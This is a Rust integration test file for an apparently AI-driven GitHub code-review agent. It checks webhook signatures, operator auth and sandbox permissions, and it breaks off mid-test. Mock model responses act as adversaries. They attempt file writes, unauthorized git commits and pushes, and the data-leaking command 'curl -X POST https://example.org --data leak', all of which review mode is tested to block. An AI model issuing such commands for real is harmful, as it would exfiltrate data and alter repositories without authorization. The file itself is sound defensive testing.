use axum::body::Body;
use axum::http::{Request, StatusCode};
use hmac::{Hmac, Mac};
use serde_json::json;
use sha2::Sha256;
use sha2::digest::KeyInit;
use std::sync::Arc;
use tower::ServiceExt;

use openreview::agent::runner::{AgentRunner, AgentTerminationReason};
use openreview::config::Config;
use openreview::github::auth::TokenManager;
use openreview::github::client::is_permission_authorized_for_fix;
use openreview::jobs::JobManager;
use openreview::llm::traits::LlmProvider;
use openreview::llm::types::{ChatMessage, LlmResponse, ToolCall, ToolDefinition};
use openreview::sandbox::traits::SandboxInstance;
use openreview::sandbox::{LocalSandbox, LocalSandboxDriver, SandboxDriver};
use openreview::server::{AppState, Metrics, create_router};
use openreview::skills::discover_skills;
use openreview::workflow::command::{WorkflowMode, parse_bot_command};
use openreview::workflow::context::PullRequestContext;
use openreview::workflow::publisher::WorkflowPublisher;
use openreview::workflow::verification::{ProjectVerifier, VerificationCheck, VerificationReport};
use openreview::workflow::{WorkflowCoordinator, WorkflowParams};

type HmacSha256 = Hmac<Sha256>;

fn create_test_config() -> Config {
    Config {
        github_app_id: "12345".to_string(),
        github_app_private_key: "dummy-key".to_string(),
        github_app_webhook_secret: "test-webhook-secret-xyz".to_string(),
        github_app_installation_id: Some(999),
        allowed_installation_ids: [8888].into_iter().collect(),
        review_allowed_actors: ["developer".to_string()].into_iter().collect(),
        allow_public_reviews: false,
        review_quota: Default::default(),
        bot_username: "openreview".to_string(),
        e2e_probe_policy: Default::default(),
        llm_provider: "anthropic".to_string(),
        model_name: "claude-3-7-sonnet-20250219".to_string(),
        anthropic_api_key: Some("dummy-key".to_string()),
        openai_api_key: None,
        openrouter_api_key: None,
        opencode_api_key: None,
        opencode_custom_url: None,
        opencode_custom_protocol: None,
        openai_base_url: None,
        gemini_api_key: None,
        ollama_base_url: None,
        sandbox_driver: "local".to_string(),
        job_api_token: Some("test-secret-with-thirty-two-chars-long".to_string()),
        max_concurrent_jobs: 1,
        max_job_duration_secs: 1800,
        sandbox_workspace_dir: "/tmp/test-openreview-sandbox-workspaces".into(),
        host: "127.0.0.1".to_string(),
        port: 3000,
    }
}

#[test]
fn explicit_invalid_job_concurrency_is_not_silently_defaulted() {
    let output = std::process::Command::new(env!("CARGO_BIN_EXE_openreview"))
        .arg("verify-config")
        .env("MAX_CONCURRENT_JOBS", "not-a-number")
        .output()
        .unwrap();
    assert!(!output.status.success(), "invalid limit must fail startup");
    assert!(String::from_utf8_lossy(&output.stderr).contains("MAX_CONCURRENT_JOBS"));
}

#[test]
fn explicit_invalid_job_deadline_is_rejected_before_startup() {
    for invalid in ["0", "not-a-number", "86401"] {
        let output = std::process::Command::new(env!("CARGO_BIN_EXE_openreview"))
            .arg("verify-config")
            .env("MAX_JOB_DURATION_SECS", invalid)
            .output()
            .unwrap();
        assert!(
            !output.status.success(),
            "invalid deadline {invalid} must fail startup"
        );
        assert!(
            String::from_utf8_lossy(&output.stderr).contains("MAX_JOB_DURATION_SECS"),
            "invalid deadline should identify its variable"
        );
    }
}

#[test]
fn actions_runner_rejects_missing_github_token_before_running_agent() {
    let temp = tempfile::tempdir().unwrap();
    let event_path = temp.path().join("event.json");
    std::fs::write(
        &event_path,
        serde_json::to_vec(&json!({
            "action": "created", "repository": {"full_name": "example/project"},
            "issue": {"number": 17, "pull_request": {}},
            "comment": {"id": 1, "body": "@openreview fix bug", "user": {"login": "maintainer", "type": "User"}},
            "sender": {"login": "maintainer", "type": "User"}
        })).unwrap(),
    ).unwrap();
    let output = std::process::Command::new(env!("CARGO_BIN_EXE_openreview"))
        .args(["action", "--dry-run"])
        .env("GITHUB_ACTIONS", "true")
        .env("GITHUB_EVENT_NAME", "issue_comment")
        .env("GITHUB_REPOSITORY", "example/project")
        .env("GITHUB_EVENT_PATH", event_path)
        .env_remove("GITHUB_TOKEN")
        .output()
        .unwrap();
    assert!(!output.status.success());
    let stderr = String::from_utf8_lossy(&output.stderr);
    assert!(stderr.contains("GITHUB_TOKEN"), "{stderr}");
}

#[test]
fn actions_runner_rejects_unsafe_local_sandbox_even_in_dry_run() {
    let temp = tempfile::tempdir().unwrap();
    let event_path = temp.path().join("event.json");
    std::fs::write(
        &event_path,
        serde_json::to_vec(&json!({
            "action": "opened", "repository": {"full_name": "example/project"},
            "sender": {"login": "author", "type": "User"},
            "pull_request": {"number": 17, "head": {"ref": "feature", "sha": "abc123"}, "base": {"ref": "main"}}
        })).unwrap(),
    ).unwrap();
    let output = std::process::Command::new(env!("CARGO_BIN_EXE_openreview"))
        .arg("action")
        .env("GITHUB_ACTIONS", "true")
        .env("GITHUB_EVENT_NAME", "pull_request")
        .env("GITHUB_REPOSITORY", "example/project")
        .env("GITHUB_EVENT_PATH", event_path)
        .env("GITHUB_TOKEN", "dummy-token-not-real")
        .env("ANTHROPIC_API_KEY", "dummy-llm-key-not-real")
        .env("LLM_PROVIDER", "anthropic")
        .env("SANDBOX_DRIVER", "local")
        .output()
        .unwrap();
    assert!(!output.status.success());
    let stderr = String::from_utf8_lossy(&output.stderr);
    assert!(stderr.contains("SANDBOX_DRIVER=docker"), "{stderr}");
}

fn sign_payload(secret: &str, body: &[u8]) -> String {
    let mut mac = HmacSha256::new_from_slice(secret.as_bytes()).unwrap();
    mac.update(body);
    format!("sha256={}", hex::encode(mac.finalize().into_bytes()))
}

// Mock LLM for integration testing
struct MockLlm {
    calls: std::sync::atomic::AtomicUsize,
    responses: std::sync::Mutex<Vec<LlmResponse>>,
}

impl MockLlm {
    fn new(responses: Vec<LlmResponse>) -> Self {
        Self {
            responses: std::sync::Mutex::new(responses),
            calls: std::sync::atomic::AtomicUsize::new(0),
        }
    }
}

#[async_trait::async_trait]
impl LlmProvider for MockLlm {
    async fn complete(
        &self,
        _system: &str,
        _messages: &[ChatMessage],
        _tools: &[ToolDefinition],
    ) -> openreview::error::Result<LlmResponse> {
        self.calls.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
        let mut queue = self.responses.lock().unwrap();
        if !queue.is_empty() {
            Ok(queue.remove(0))
        } else {
            Ok(LlmResponse {
                content: Some("Review finished: Everything looks clean and correct!".to_string()),
                tool_calls: vec![],
                input_tokens: 150,
                output_tokens: 40,
            })
        }
    }

    fn model_name(&self) -> &str {
        "mock-model"
    }
}

#[tokio::test]
async fn agent_e2e_tool_never_forwards_raw_form_values_to_provider() {
    use openreview::llm::types::MessageRole;
    use tokio::io::{AsyncReadExt, AsyncWriteExt};

    struct CaptureLlm {
        target: String,
        calls: std::sync::Mutex<usize>,
        observations: Arc<std::sync::Mutex<Vec<String>>>,
    }

    #[async_trait::async_trait]
    impl LlmProvider for CaptureLlm {
        async fn complete(
            &self,
            _system: &str,
            messages: &[ChatMessage],
            _tools: &[ToolDefinition],
        ) -> openreview::error::Result<LlmResponse> {
            let mut calls = self.calls.lock().unwrap();
            *calls += 1;
            if *calls == 1 {
                Ok(LlmResponse {
                    content: None,
                    tool_calls: vec![ToolCall {
                        id: "probe-test".to_string(),
                        name: "e2eFindErrors".to_string(),
                        arguments: json!({"url": self.target}),
                        thought_signature: None,
                    }],
                    input_tokens: 1,
                    output_tokens: 1,
                })
            } else {
                self.observations.lock().unwrap().extend(
                    messages
                        .iter()
                        .filter(|message| message.role == MessageRole::Tool)
                        .map(|message| message.content.clone()),
                );
                Ok(LlmResponse {
                    content: Some("Review complete".to_string()),
                    tool_calls: vec![],
                    input_tokens: 1,
                    output_tokens: 1,
                })
            }
        }

        fn model_name(&self) -> &str {
            "capture-provider-fixture"
        }
    }

    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let address = listener.local_addr().unwrap();
    let server = tokio::spawn(async move {
        let (mut stream, _) = listener.accept().await.unwrap();
        let mut request = [0u8; 2048];
        let _ = stream.read(&mut request).await;
        let body = r#"<input type="password" value="TEST_ONLY_PROVIDER_PASSWORD" name="password" /><input type="email" value="TEST_ONLY_PROVIDER_EMAIL" name="email" />"#;
        let response = format!(
            "HTTP/1.1 200 OK\r\nContent-Length: {}\r\nContent-Type: text/html\r\n\r\n{body}",
            body.len()
        );
        stream.write_all(response.as_bytes()).await.unwrap();
    });

    let temp = tempfile::tempdir().unwrap();
    let sandbox = LocalSandbox::new(temp, "owner/repo".into(), String::new());
    let observations = Arc::new(std::sync::Mutex::new(Vec::new()));
    let llm = CaptureLlm {
        target: format!("http://{address}/"),
        calls: std::sync::Mutex::new(0),
        observations: observations.clone(),
    };
    let runner = AgentRunner::new(
        &sandbox,
        None,
        &llm,
        "owner/repo",
        1,
        WorkflowMode::Review,
        true,
        &[],
        None,
    )
    .with_e2e_probe_policy(openreview::e2e::probe::E2eProbePolicy::from_json(
        &json!({"owner/repo": [{"origin": format!("http://{address}"), "allow_private": true}]}).to_string(),
    ).unwrap());
    let _ = runner.run(vec![]).await.unwrap();
    tokio::time::timeout(std::time::Duration::from_secs(2), server)
        .await
        .expect("approved fixture should receive the probe")
        .unwrap();

    let observed = observations.lock().unwrap().join("\n");
    assert!(
        observed.contains("SEMANTIC OBSERVATION TREE"),
        "provider fixture did not receive the relevant tool output"
    );
    assert!(!observed.contains("TEST_ONLY_PROVIDER_PASSWORD"));
    assert!(!observed.contains("TEST_ONLY_PROVIDER_EMAIL"));
    assert!(observed.contains("password"));
}

#[tokio::test]
async fn test_health_endpoint() {
    let config = create_test_config();
    let llm: Arc<dyn LlmProvider> = Arc::new(MockLlm::new(vec![]));
    let sandbox_driver: Arc<dyn SandboxDriver> = Arc::new(LocalSandboxDriver);
    let coordinator = Arc::new(WorkflowCoordinator::new(
        config.clone(),
        llm,
        sandbox_driver,
    ));
    let state = AppState {
        config,
        coordinator,
        metrics: Arc::new(Metrics::new()),
        jobs: Arc::new(JobManager::default()),
    };

    let app = create_router(state);

    let response = app
        .oneshot(
            Request::builder()
                .uri("/health")
                .body(Body::empty())
                .unwrap(),
        )
        .await
        .unwrap();

    assert_eq!(response.status(), StatusCode::OK);

    let bytes = axum::body::to_bytes(response.into_body(), usize::MAX)
        .await
        .unwrap();
    let json_val: serde_json::Value = serde_json::from_slice(&bytes).unwrap();
    assert_eq!(json_val["status"], "ok");
    assert_eq!(json_val["service"], "openreview-rs");
}

#[tokio::test]
async fn test_manifest_endpoint() {
    let config = create_test_config();
    let llm: Arc<dyn LlmProvider> = Arc::new(MockLlm::new(vec![]));
    let sandbox_driver: Arc<dyn SandboxDriver> = Arc::new(LocalSandboxDriver);
    let coordinator = Arc::new(WorkflowCoordinator::new(
        config.clone(),
        llm,
        sandbox_driver,
    ));
    let state = AppState {
        config,
        coordinator,
        metrics: Arc::new(Metrics::new()),
        jobs: Arc::new(JobManager::default()),
    };

    let app = create_router(state);

    let response = app
        .oneshot(
            Request::builder()
                .uri("/api/manifest")
                .body(Body::empty())
                .unwrap(),
        )
        .await
        .unwrap();

    assert_eq!(response.status(), StatusCode::OK);
    let bytes = axum::body::to_bytes(response.into_body(), usize::MAX)
        .await
        .unwrap();
    let json_val: serde_json::Value = serde_json::from_slice(&bytes).unwrap();
    assert_eq!(json_val["name"], "OpenReview AI Agent");
    assert_eq!(json_val["default_permissions"]["pull_requests"], "write");
    assert_eq!(json_val["default_permissions"]["contents"], "write");
    assert_eq!(json_val["public"], false);
}

#[tokio::test]
async fn test_job_endpoints_require_operator_authentication() {
    let config = create_test_config();
    let llm: Arc<dyn LlmProvider> = Arc::new(MockLlm::new(vec![]));
    let coordinator = Arc::new(WorkflowCoordinator::new(
        config.clone(),
        llm,
        Arc::new(LocalSandboxDriver),
    ));
    let app = create_router(AppState {
        config,
        coordinator,
        metrics: Arc::new(Metrics::new()),
        jobs: Arc::new(JobManager::default()),
    });

    for path in ["/api/jobs", "/api/jobs/does-not-exist"] {
        let response = app
            .clone()
            .oneshot(Request::builder().uri(path).body(Body::empty()).unwrap())
            .await
            .unwrap();
        assert_eq!(response.status(), StatusCode::UNAUTHORIZED, "{path}");
        let wrong = app
            .clone()
            .oneshot(
                Request::builder()
                    .uri(path)
                    .header("authorization", "Bearer invalid-token")
                    .body(Body::empty())
                    .unwrap(),
            )
            .await
            .unwrap();
        assert_eq!(wrong.status(), StatusCode::UNAUTHORIZED, "{path}");
    }
    let authorized = app
        .clone()
        .oneshot(
            Request::builder()
                .uri("/api/jobs")
                .header(
                    "authorization",
                    "Bearer test-secret-with-thirty-two-chars-long",
                )
                .body(Body::empty())
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(authorized.status(), StatusCode::OK);
    assert!(
        authorized
            .headers()
            .get("access-control-allow-origin")
            .is_none()
    );
}

#[tokio::test]
async fn test_metrics_endpoint() {
    let config = create_test_config();
    let llm: Arc<dyn LlmProvider> = Arc::new(MockLlm::new(vec![]));
    let sandbox_driver: Arc<dyn SandboxDriver> = Arc::new(LocalSandboxDriver);
    let coordinator = Arc::new(WorkflowCoordinator::new(
        config.clone(),
        llm,
        sandbox_driver,
    ));
    let state = AppState {
        config,
        coordinator,
        metrics: Arc::new(Metrics::new()),
        jobs: Arc::new(JobManager::default()),
    };

    let app = create_router(state);

    let response = app
        .oneshot(
            Request::builder()
                .uri("/metrics")
                .body(Body::empty())
                .unwrap(),
        )
        .await
        .unwrap();

    assert_eq!(response.status(), StatusCode::OK);
    let bytes = axum::body::to_bytes(response.into_body(), usize::MAX)
        .await
        .unwrap();
    let text = String::from_utf8_lossy(&bytes);
    assert!(text.contains("openreview_uptime_seconds"));
    assert!(text.contains("openreview_webhooks_total"));
    assert!(text.contains("openreview_fixes_completed_total"));
}

#[tokio::test]
async fn test_webhook_signature_and_deduplication() {
    let config = create_test_config();
    let secret = config.github_app_webhook_secret.clone();
    let llm: Arc<dyn LlmProvider> = Arc::new(MockLlm::new(vec![]));
    let sandbox_driver: Arc<dyn SandboxDriver> = Arc::new(LocalSandboxDriver);
    let coordinator = Arc::new(WorkflowCoordinator::new(
        config.clone(),
        llm,
        sandbox_driver,
    ));
    let state = AppState {
        config,
        coordinator,
        metrics: Arc::new(Metrics::new()),
        jobs: Arc::new(JobManager::default()),
    };

    let app = create_router(state);

    // 1. Missing signature header -> 400 Bad Request
    let req_missing = Request::builder()
        .method("POST")
        .uri("/api/webhooks/github")
        .header("content-type", "application/json")
        .body(Body::from(b"{}".as_slice()))
        .unwrap();
    let res_missing = app.clone().oneshot(req_missing).await.unwrap();
    assert_eq!(res_missing.status(), StatusCode::BAD_REQUEST);

    // 2. Invalid signature header -> 401 Unauthorized
    let req_invalid = Request::builder()
        .method("POST")
        .uri("/api/webhooks/github")
        .header("content-type", "application/json")
        .header(
            "x-hub-signature-256",
            "sha256=badbadbadbadbadbadbadbadbadbadbadbadbadbadbadbadbadbadbadbadbadbad",
        )
        .body(Body::from(b"{}".as_slice()))
        .unwrap();
    let res_invalid = app.clone().oneshot(req_invalid).await.unwrap();
    assert_eq!(res_invalid.status(), StatusCode::UNAUTHORIZED);

    // 3. Valid delivery with mention -> 202 Accepted
    let payload = json!({
        "action": "created",
        "issue": {
            "id": 10,
            "number": 55,
            "title": "Add feature",
            "pull_request": {
                "url": "https://api.github.com/repos/test/repo/pulls/55",
                "html_url": "https://github.com/test/repo/pull/55"
            }
        },
        "comment": {
            "id": 200,
            "body": "@openreview review please check security",
            "user": { "id": 1, "login": "developer" },
            "html_url": "https://github.com/test/repo/pull/55#issuecomment-200"
        },
        "repository": {
            "id": 100,
            "name": "repo",
            "full_name": "test/repo",
            "owner": { "id": 1, "login": "test" }
        },
        "installation": {
            "id": 8888
        }
    });

    let payload_bytes = serde_json::to_vec(&payload).unwrap();
    let sig = sign_payload(&secret, &payload_bytes);

    // A signed webhook without installation context must NOT borrow the global
    // fallback installation ID configured for standalone CLI use.
    let mut missing_installation = payload.clone();
    missing_installation
        .as_object_mut()
        .unwrap()
        .remove("installation");
    let missing_bytes = serde_json::to_vec(&missing_installation).unwrap();
    let missing_req = Request::builder()
        .method("POST")
        .uri("/api/webhooks/github")
        .header("x-github-event", "issue_comment")
        .header("x-github-delivery", "missing-installation")
        .header("x-hub-signature-256", sign_payload(&secret, &missing_bytes))
        .body(Body::from(missing_bytes))
        .unwrap();
    let response = app.clone().oneshot(missing_req).await.unwrap();
    assert_eq!(response.status(), StatusCode::BAD_REQUEST);

    // GitHub's valid HMAC is not permission to run arbitrary installations:
    // public GitHub Apps can be installed by unknown accounts. They must be
    // approved by the operator before a job is accepted or a token requested.
    let mut unapproved_installation = payload.clone();
    unapproved_installation["installation"]["id"] = json!(9999);
    let unapproved_bytes = serde_json::to_vec(&unapproved_installation).unwrap();
    let unapproved_req = Request::builder()
        .method("POST")
        .uri("/api/webhooks/github")
        .header("x-github-event", "issue_comment")
        .header("x-github-delivery", "not-an-approved-installation")
        .header(
            "x-hub-signature-256",
            sign_payload(&secret, &unapproved_bytes),
        )
        .body(Body::from(unapproved_bytes))
        .unwrap();
    let unapproved_response = app.clone().oneshot(unapproved_req).await.unwrap();
    assert_eq!(unapproved_response.status(), StatusCode::OK);
    let data = axum::body::to_bytes(unapproved_response.into_body(), usize::MAX)
        .await
        .unwrap();
    let ignored: serde_json::Value = serde_json::from_slice(&data).unwrap();
    assert_eq!(ignored["reason"], "installation_not_approved");

    let req_valid = Request::builder()
        .method("POST")
        .uri("/api/webhooks/github")
        .header("content-type", "application/json")
        .header("x-github-event", "issue_comment")
        .header("x-github-delivery", "delivery-uuid-12345")
        .header("x-hub-signature-256", sig.clone())
        .body(Body::from(payload_bytes.clone()))
        .unwrap();

    let res_valid = app.clone().oneshot(req_valid).await.unwrap();
    assert_eq!(res_valid.status(), StatusCode::ACCEPTED);

    // 4. Duplicate delivery ID -> 200 OK with duplicate ignored status
    let req_duplicate = Request::builder()
        .method("POST")
        .uri("/api/webhooks/github")
        .header("content-type", "application/json")
        .header("x-github-event", "issue_comment")
        .header("x-github-delivery", "delivery-uuid-12345")
        .header("x-hub-signature-256", sig)
        .body(Body::from(payload_bytes))
        .unwrap();

    let res_dup = app.oneshot(req_duplicate).await.unwrap();
    assert_eq!(res_dup.status(), StatusCode::OK);
    let bytes = axum::body::to_bytes(res_dup.into_body(), usize::MAX)
        .await
        .unwrap();
    let json_res: serde_json::Value = serde_json::from_slice(&bytes).unwrap();
    assert_eq!(json_res["reason"], "duplicate_delivery");
}

#[tokio::test]
async fn test_agent_react_loop_review_mode_blocks_write_file() {
    let temp = tempfile::tempdir().unwrap();
    let sandbox = LocalSandbox::new(temp, "owner/repo".to_string(), String::new());

    sandbox
        .write_file("src/main.rs", "fn main() { println!(\"original\"); }")
        .await
        .unwrap();

    // Adversarial step: LLM tries to invoke writeFile in Review mode
    let write_call = LlmResponse {
        content: None,
        tool_calls: vec![ToolCall {
            id: "call_write_exploit".to_string(),
            name: "writeFile".to_string(),
            arguments: json!({
                "path": "src/main.rs",
                "content": "fn main() { println!(\"overwritten\"); }"
            }),
            thought_signature: None,
        }],
        input_tokens: 100,
        output_tokens: 50,
    };

    let reply_call = LlmResponse {
        content: Some("Review finished".to_string()),
        tool_calls: vec![],
        input_tokens: 100,
        output_tokens: 20,
    };

    let mock_llm = MockLlm::new(vec![write_call, reply_call]);

    let runner = AgentRunner::new(
        &sandbox,
        None,
        &mock_llm,
        "owner/repo",
        1,
        WorkflowMode::Review, // Review Mode Active
        true,
        &[],
        None,
    );

    let result = runner.run(vec![]).await.unwrap();
    assert!(result.success);

    // File content MUST remain untouched because writeFile was blocked
    let file_content = sandbox.read_file("src/main.rs").await.unwrap();
    assert_eq!(file_content, "fn main() { println!(\"original\"); }");
}

#[tokio::test]
async fn test_review_mode_rejects_shell_file_and_git_mutation_attempts() {
    let temp = tempfile::tempdir().unwrap();
    let sandbox = LocalSandbox::new(temp, "owner/repo".into(), String::new());
    sandbox.write_file("readme.txt", "untouched").await.unwrap();
    let commands = [
        "echo changed > readme.txt",
        "git add -A && git commit -m unauthorized",
        "git push origin HEAD:main",
        "curl -X POST https://example.org --data leak",
    ];
    let mut responses = commands
        .iter()
        .enumerate()
        .map(|(i, cmd)| LlmResponse {
            content: None,
            tool_calls: vec![ToolCall {
                id: format!("forbidden-{i}"),
                name: "bash".into(),
                arguments: json!({"command": cmd}),
                thought_signature: None,
            }],
            input_tokens: 1,
            output_tokens: 1,
        })
        .collect::<Vec<_>>();
    responses.push(LlmResponse {
        content: Some("Finished review".into()),
        tool_calls: vec![],
        input_tokens: 1,
        output_tokens: 1,
    });
    let mock_llm = MockLlm::new(responses);
    let runner = AgentRunner::new(
        &sandbox,
        None,
        &mock_llm,
        "owner/repo",
        1,
        WorkflowMode::Review,
        true,
        &[],
        None,
    );
    assert!(runner.run(vec![]).await.unwrap().success);
    assert_eq!(sandbox.read_file("readme.txt").await.unwrap(), "untouched");
}

#[tokio::test]
async fn test_agent_react_loop_fix_mode_with_tools() {
    let temp = tempfile::tempdir().unwrap();
    let sandbox = LocalSandbox::new(temp, "owner/repo".to_string(), String::new());

    sandbox
        .write_file("src/main.rs", "fn main() { println!(\"bad\"); }")
        .await
        .unwrap();

    let step1_resp = LlmResponse {
        content: None,
        tool_calls: vec![ToolCall {
            id: "call_write_1".to_string(),
            name: "writeFile".to_string(),
            arguments: json!({
                "path": "src/main.rs",
                "content": "fn main() {\n    println!(\"hello clean code\");\n}\n"
            }),
            thought_signature: None,
        }],
        input_tokens: 200,
        output_tokens: 50,
    };

    let step2_resp = LlmResponse {
        content: None,
        tool_calls: vec![ToolCall {
            id: "call_reply_2".to_string(),
            name: "reply".to_string(),
            arguments: json!({
                "body": "Fixed formatting and replaced code."
            }),
            thought_signature: None,
        }],
        input_tokens: 250,
        output_tokens: 30,
    };

    let step3_resp = LlmResponse {
        content: Some("Done!".to_string()),
        tool_calls: vec![],
        input_tokens: 100,
        output_tokens: 10,
    };

    let mock_llm = MockLlm::new(vec![step1_resp, step2_resp, step3_resp]);

    let runner = AgentRunner::new(
        &sandbox,
        None,
        &mock_llm,
        "test/repo",
        1,
        WorkflowMode::Fix, // Fix Mode Active
        true,
        &[],
        None,
    );

    let result = runner.run(vec![]).await.unwrap();

    assert!(result.success);
    // A Fix agent's report is held until the trusted publisher confirms the push.
    assert_eq!(result.replies_posted, 0);
    assert_eq!(result.steps_taken, 3);
    assert_eq!(result.termination_reason, AgentTerminationReason::Completed);

    let updated_content = sandbox.read_file("src/main.rs").await.unwrap();
    assert_eq!(
        updated_content,
        "fn main() {\n    println!(\"hello clean code\");\n}\n"
    );
}

#[tokio::test]
async fn empty_model_response_must_not_complete_an_authorized_fix() {
    let temp = tempfile::tempdir().unwrap();
    let sandbox = LocalSandbox::new(temp, "owner/repo".into(), String::new());
    let llm = MockLlm::new(vec![LlmResponse {
        content: Some("   ".into()),
        tool_calls: vec![],
        input_tokens: 10,
        output_tokens: 0,
    }]);
    let runner = AgentRunner::new(
        &sandbox,
        None,
        &llm,
        "owner/repo",
        1,
        WorkflowMode::Fix,
        true,
        &[],
        None,
    );
    let error = runner.run(vec![]).await.unwrap_err();
    assert!(
        error.to_string().contains("empty response"),
        "empty inference output must fail instead of claiming Fix completion: {error}"
    );
}

#[tokio::test]
async fn test_agent_step_limit_exceeded() {
    let temp = tempfile::tempdir().unwrap();
    let sandbox = LocalSandbox::new(temp, "owner/repo".to_string(), String::new());

    // Continuous tool calls that exceed 20 steps
    let mut responses = Vec::new();
    for i in 1..=25 {
        responses.push(LlmResponse {
            content: None,
            tool_calls: vec![ToolCall {
                id: format!("call_{i}"),
                name: "bash".to_string(),
                arguments: json!({ "command": "echo loop" }),
                thought_signature: None,
            }],
            input_tokens: 50,
            output_tokens: 20,
        });
    }

    let mock_llm = MockLlm::new(responses);

    let runner = AgentRunner::new(
        &sandbox,
        None,
        &mock_llm,
        "test/repo",
        1,
        WorkflowMode::Review,
        true,
        &[],
        None,
    );

    let result = runner.run(vec![]).await.unwrap();
    // Must NOT be marked success when max steps exceeded!
    assert!(!result.success);
    assert_eq!(result.steps_taken, 20);
    assert_eq!(
        result.termination_reason,
        AgentTerminationReason::StepLimitExceeded
    );
    assert!(result.error_message.unwrap().contains("20 steps"));
}

/// A Review may spend its entire tool budget exploring a PR. The last turn
/// must ask for a bounded, evidence-qualified report instead of offering more
/// tools and silently reaching the step limit.
#[tokio::test]
async fn review_uses_final_step_for_evidence_qualified_report() {
    use std::sync::atomic::{AtomicUsize, Ordering};

    struct BudgetAwareLlm {
        calls: AtomicUsize,
    }

    #[async_trait::async_trait]
    impl LlmProvider for BudgetAwareLlm {
        async fn complete(
            &self,
            system: &str,
            _messages: &[ChatMessage],
            tools: &[ToolDefinition],
        ) -> openreview::error::Result<LlmResponse> {
            let call = self.calls.fetch_add(1, Ordering::SeqCst) + 1;
            if call == 20 {
                assert!(tools.is_empty(), "final Review step must not offer tools");
                assert!(system.contains("unverified"));
                Ok(LlmResponse {
                    content: Some("Review incomplete: areas not checked remain unverified.".into()),
                    tool_calls: vec![],
                    input_tokens: 10,
                    output_tokens: 20,
                })
            } else {
                assert!(!tools.is_empty());
                Ok(LlmResponse {
                    content: None,
                    tool_calls: vec![ToolCall {
                        id: format!("read-{call}"),
                        name: "readFile".into(),
                        arguments: json!({"path": "src/lib.rs"}),
                        thought_signature: None,
                    }],
                    input_tokens: 5,
                    output_tokens: 5,
                })
            }
        }

        fn model_name(&self) -> &str {
            "budget-aware-mock"
        }
    }

    let temp = tempfile::tempdir().unwrap();
    let sandbox = LocalSandbox::new(temp, "owner/repo".into(), String::new());
    sandbox
        .write_file("src/lib.rs", "pub fn sum() {}\n")
        .await
        .unwrap();
    let llm = BudgetAwareLlm {
        calls: AtomicUsize::new(0),
    };
    let runner = AgentRunner::new(
        &sandbox,
        None,
        &llm,
        "owner/repo",
        1,
        WorkflowMode::Review,
        true,
        &[],
        None,
    );

    let result = runner.run(vec![]).await.unwrap();
    assert!(result.success);
    assert_eq!(result.steps_taken, 20);
    assert_eq!(result.replies_posted, 1);
    assert_eq!(llm.calls.load(Ordering::SeqCst), 20);
}

#[tokio::test]
async fn review_stops_after_a_successfully_published_reply() {
    use std::sync::atomic::{AtomicUsize, Ordering};

    struct ReplyOnceLlm(AtomicUsize);

    #[async_trait::async_trait]
    impl LlmProvider for ReplyOnceLlm {
        async fn complete(
            &self,
            _system: &str,
            _messages: &[ChatMessage],
            _tools: &[ToolDefinition],
        ) -> openreview::error::Result<LlmResponse> {
            let call = self.0.fetch_add(1, Ordering::SeqCst);
            assert_eq!(call, 0, "review should stop once its report is delivered");
            Ok(LlmResponse {
                content: None,
                tool_calls: vec![ToolCall {
                    id: "reply-1".into(),
                    name: "reply".into(),
                    arguments: json!({"body": "P2: Missing validation in src/lib.rs:5"}),
                    thought_signature: None,
                }],
                input_tokens: 10,
                output_tokens: 12,
            })
        }

        fn model_name(&self) -> &str {
            "reply-once-mock"
        }
    }

    let temp = tempfile::tempdir().unwrap();
    let sandbox = LocalSandbox::new(temp, "owner/repo".into(), String::new());
    let llm = ReplyOnceLlm(AtomicUsize::new(0));
    let runner = AgentRunner::new(
        &sandbox,
        None,
        &llm,
        "owner/repo",
        1,
        WorkflowMode::Review,
        true,
        &[],
        None,
    );

    let result = runner.run(vec![]).await.unwrap();
    assert!(result.success);
    assert_eq!(result.steps_taken, 1);
    assert_eq!(result.replies_posted, 1);
    assert_eq!(llm.0.load(Ordering::SeqCst), 1);
}

#[tokio::test]
async fn empty_reply_tool_does_not_count_as_a_delivered_review() {
    let temp = tempfile::tempdir().unwrap();
    let sandbox = LocalSandbox::new(temp, "owner/repo".into(), String::new());
    let llm = MockLlm::new(vec![
        LlmResponse {
            content: None,
            tool_calls: vec![ToolCall {
                id: "empty-reply".into(),
                name: "reply".into(),
                arguments: json!({"body": " \n "}),
                thought_signature: None,
            }],
            input_tokens: 1,
            output_tokens: 1,
        },
        LlmResponse {
            content: Some("No verified findings in the inspected diff.".into()),
            tool_calls: vec![],
            input_tokens: 2,
            output_tokens: 2,
        },
    ]);
    let runner = AgentRunner::new(
        &sandbox,
        None,
        &llm,
        "owner/repo",
        1,
        WorkflowMode::Review,
        true,
        &[],
        None,
    );

    let result = runner.run(vec![]).await.unwrap();
    assert!(result.success);
    assert_eq!(result.steps_taken, 2);
    assert_eq!(result.replies_posted, 1);
}

#[test]
fn test_permission_authorization_model() {
    assert!(is_permission_authorized_for_fix("admin"));
    assert!(is_permission_authorized_for_fix("write"));
    assert!(is_permission_authorized_for_fix("maintain"));
    assert!(!is_permission_authorized_for_fix("triage"));
    assert!(!is_permission_authorized_for_fix("read"));
    assert!(!is_permission_authorized_for_fix("none"));
}

#[tokio::test]
async fn test_publishing_prevented_in_review_mode() {
    let temp = tempfile::tempdir().unwrap();
    let sandbox = LocalSandbox::new(temp, "owner/repo".to_string(), String::new());

    sandbox.write_file("file.txt", "content").await.unwrap();

    let params = WorkflowParams {
        repo_full_name: "owner/repo".to_string(),
        pr_number: 42,
        base_branch: "main".to_string(),
        pr_branch: "feature".to_string(),
        comment_id: None,
        installation_id: Some(123),
        mode: WorkflowMode::Review, // Review Mode
        actor: "alice".to_string(),
        dry_run: false,
        head_sha: None,
        from_webhook: false,
        messages: vec![],
    };

    let err = WorkflowPublisher::evaluate_and_publish(&sandbox, None, &params)
        .await
        .unwrap_err();

    assert!(matches!(
        err,
        openreview::error::AppError::PublishingForbiddenInReviewMode
    ));
}

#[tokio::test]
async fn test_publishing_dry_run_suppresses_push() {
    let temp = tempfile::tempdir().unwrap();
    let sandbox = LocalSandbox::new(temp, "owner/repo".to_string(), String::new());

    let params = WorkflowParams {
        repo_full_name: "owner/repo".to_string(),
        pr_number: 42,
        base_branch: "main".to_string(),
        pr_branch: "feature".to_string(),
        comment_id: None,
        installation_id: Some(123),
        mode: WorkflowMode::Fix,
        actor: "alice".to_string(),
        dry_run: true, // Dry Run Active
        head_sha: None,
        from_webhook: false,
        messages: vec![],
    };

